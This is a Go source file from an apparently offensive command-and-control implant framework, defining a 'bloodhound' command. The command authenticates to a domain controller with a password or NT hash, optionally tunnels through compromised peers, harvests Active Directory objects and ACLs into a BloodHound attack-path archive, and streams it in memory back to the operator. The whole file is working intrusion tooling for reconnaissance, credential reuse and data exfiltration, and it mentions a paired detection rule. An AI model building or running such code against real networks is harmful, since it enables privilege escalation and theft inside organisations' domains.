//go:build !nocap_recon

package command

import (
	"bytes"
	"context"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/node"
	"internal/sync-mesh/pkg/recon"
	"internal/sync-mesh/pkg/recon/bloodhound"
	"internal/sync-mesh/pkg/via"
)

// BloodHoundCommand collects Active-Directory objects (incl. binary security
// descriptors) over LDAP from the peer's network position and converts them,
// Go-natively, into a BloodHound Community Edition ingest .zip — the offensive
// equivalent of bofhound, with ACL/DACL attack-path edges (GenericAll, WriteDacl,
// ForceChangePassword, DCSync, AddKeyCredentialLink, ...).
//
// The collection can far exceed the mesh's command-response size cap, so the
// resulting zip is NOT returned in the command string: it is streamed back to the
// operator's local disk over the file-transfer channel (same mechanism as
// `download`), built entirely in memory so nothing touches the target's disk.
//
// OPSEC: LDAP bind + the broad SD-reading searches are ACTIVE and generate the
// SharpHound/bofhound collection signature (nTSecurityDescriptor reads with the
// SD_FLAGS control across all object classes) — paired with
// detection/sigma/bloodhound_ldap_collection.yml. Credentials ride the encrypted
// mesh in args; use the controller's -env form and never put secrets on argv.
type BloodHoundCommand struct {
	node        *node.Node
	fileHandler *FileHandler
}

// NewBloodHoundCommand builds the command. n may be nil (then --via is
// unavailable); fh is required to stream the result to the operator.
func NewBloodHoundCommand(n *node.Node, fh *FileHandler) *BloodHoundCommand {
	return &BloodHoundCommand{node: n, fileHandler: fh}
}

func (c *BloodHoundCommand) Name() string { return "bloodhound" }
func (c *BloodHoundCommand) Description() string {
	return "Collect AD over LDAP -> BloodHound CE ingest .zip (Go-native bofhound; ACL edges), streamed to the operator"
}

const bloodhoundUsage = "usage: bloodhound <host> <user> <pass|nthash|-env> " +
	"[--domain D] [--base-dn DN] [--ldaps] [--starttls] [--insecure] [--simple-bind] [--port N] " +
	"[--out PATH] [--raw] [--via PEER[,PEER...]]"

// Execute collects, converts and streams the BloodHound zip to the operator.
func (c *BloodHoundCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	toks := strings.Fields(rawArgs)

	// `convert` is an operator-LOCAL subcommand (handled in controller/repl.go);
	// it must never run on a peer (there is no operator file here).
	if len(toks) >= 1 && toks[0] == "convert" {
		return "", fmt.Errorf("`bloodhound convert` is an operator-local command (runs on the operator, not a peer)")
	}
	if len(toks) < 3 {
		return "", fmt.Errorf(bloodhoundUsage)
	}

	host, user := toks[0], toks[1]
	pass, hash := lateral.ParseSMBSecret(toks[2])
	hashHex := ""
	if len(hash) > 0 {
		hashHex = hex.EncodeToString(hash)
	}

	var (
		domain, baseDN, outPath, viaCSV   string
		port                              int
		ldaps, starttls, insecure, simple bool
		raw                               bool
	)
	rest := toks[3:]
	for i := 0; i < len(rest); i++ {
		flag := rest[i]
		next := func() (string, error) {
			if i+1 >= len(rest) {
				return "", fmt.Errorf("%s needs a value", flag)
			}
			i++
			return rest[i], nil
		}
		var err error
		var v string
		switch flag {
		case "--domain":
			if v, err = next(); err == nil {
				domain = v
			}
		case "--base-dn":
			if v, err = next(); err == nil {
				baseDN = v
			}
		case "--out":
			if v, err = next(); err == nil {
				outPath = v
			}
		case "--port":
			if v, err = next(); err == nil {
				if port, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --port %q", v)
				}
			}
		case "--via":
			if v, err = next(); err == nil {
				viaCSV = v
			}
		case "--ldaps":
			ldaps = true
		case "--starttls":
			starttls = true
		case "--insecure":
			insecure = true
		case "--simple-bind":
			simple = true
		case "--raw":
			raw = true
		default:
			return "", fmt.Errorf("unknown flag %q", flag)
		}
		if err != nil {
			return "", err
		}
	}

	if simple && !ldaps && !starttls {
		return "", fmt.Errorf("--simple-bind sends the password in cleartext; require --ldaps or --starttls")
	}
	if port == 0 {
		if ldaps {
			port = 636
		} else {
			port = 389
		}
	}

	operatorID, ok := ctx.Value("source_peer").(string)
	if !ok || operatorID == "" {
		return "", fmt.Errorf("could not determine operator peer ID (needed to stream the result back)")
	}

	ctx, cancel := context.WithTimeout(ctx, 15*time.Minute)
	defer cancel()

	dialCfg := recon.LDAPDialConfig{
		Host: host, Port: port, UseTLS: ldaps, StartTLS: starttls,
		SkipVerify: insecure, Domain: domain, User: user,
		Password: pass, Hash: hashHex, SimpleBind: simple,
	}

	// --via: tunnel the TCP connection through the mesh (the forward peer makes
	// the real DC connection).
	if viaCSV != "" {
		if c.node == nil {
			return "", fmt.Errorf("--via requires a mesh node context (unavailable here)")
		}
		hops, err := via.ParseHops(viaCSV)
		if err != nil {
			return "", err
		}
		conn, err := via.Dial(ctx, c.node, hops, net.JoinHostPort(host, strconv.Itoa(port)))
		if err != nil {
			return "", err
		}
		dialCfg.NetConn = conn
	}

	conn, err := recon.DialLDAP(ctx, dialCfg)
	if err != nil {
		return "", err
	}
	defer conn.Close()

	if baseDN == "" {
		bd, err := recon.DetectBaseDN(conn)
		if err != nil {
			return "", fmt.Errorf("auto base-dn from RootDSE failed: %w (supply --base-dn)", err)
		}
		baseDN = bd
	}

	collection, err := bloodhound.Collect(ctx, conn, baseDN, domain)
	if err != nil {
		return "", err
	}
	stamp := time.Now().UTC().Format("20060102_150405")
	collection.Collected = time.Now().UTC().Format(time.RFC3339)

	domSlug := strings.ToLower(strings.ReplaceAll(collection.Domain, ".", "_"))
	if domSlug == "" {
		domSlug = "domain"
	}

	var payload []byte
	var defaultName string
	if raw {
		payload, err = json.Marshal(collection)
		if err != nil {
			return "", fmt.Errorf("marshal raw collection: %w", err)
		}
		defaultName = fmt.Sprintf("bloodhound_%s_%s.collection.json", domSlug, stamp)
	} else {
		out, err := bloodhound.Convert(collection, stamp)
		if err != nil {
			return "", fmt.Errorf("convert to BloodHound CE: %w", err)
		}
		payload = out.Zip
		defaultName = fmt.Sprintf("bloodhound_%s_%s.zip", domSlug, stamp)
	}
	if outPath == "" {
		outPath = defaultName
	}

	// Stream the in-memory artifact to the operator's local disk (save on their
	// node). Not bound by the command-response size cap.
	stream, err := c.fileHandler.OpenFileStream(ctx, operatorID, FileHeader{Cmd: "save", Path: outPath})
	if err != nil {
		return "", fmt.Errorf("open stream to operator: %w", err)
	}
	defer stream.Close()

	nodeID, _ := ctx.Value("target_peer").(string)
	noop := func(int64, time.Duration) {}
	emitTransferProgress(ctx, transferProgressPayload{Command: "bloodhound", Phase: "start", NodeID: nodeID, TargetPath: outPath, BytesTotal: int64(len(payload))})
	copied, err := copyWithProgress(ctx, stream, bytes.NewReader(payload), 250*time.Millisecond, noop, noop)
	if err != nil {
		return "", fmt.Errorf("stream to operator: %w", err)
	}

	kind := "BloodHound CE zip"
	if raw {
		kind = "raw collection JSON (run `bloodhound convert` on the operator)"
	}
	return fmt.Sprintf("Collected %d objects from %s (base %s). Wrote %d bytes (%s) to operator:%s\nDetection: LDAP SD_FLAGS collection — see detection/sigma/bloodhound_ldap_collection.yml",
		len(collection.Objects), collection.Domain, baseDN, copied, kind, outPath), nil
}
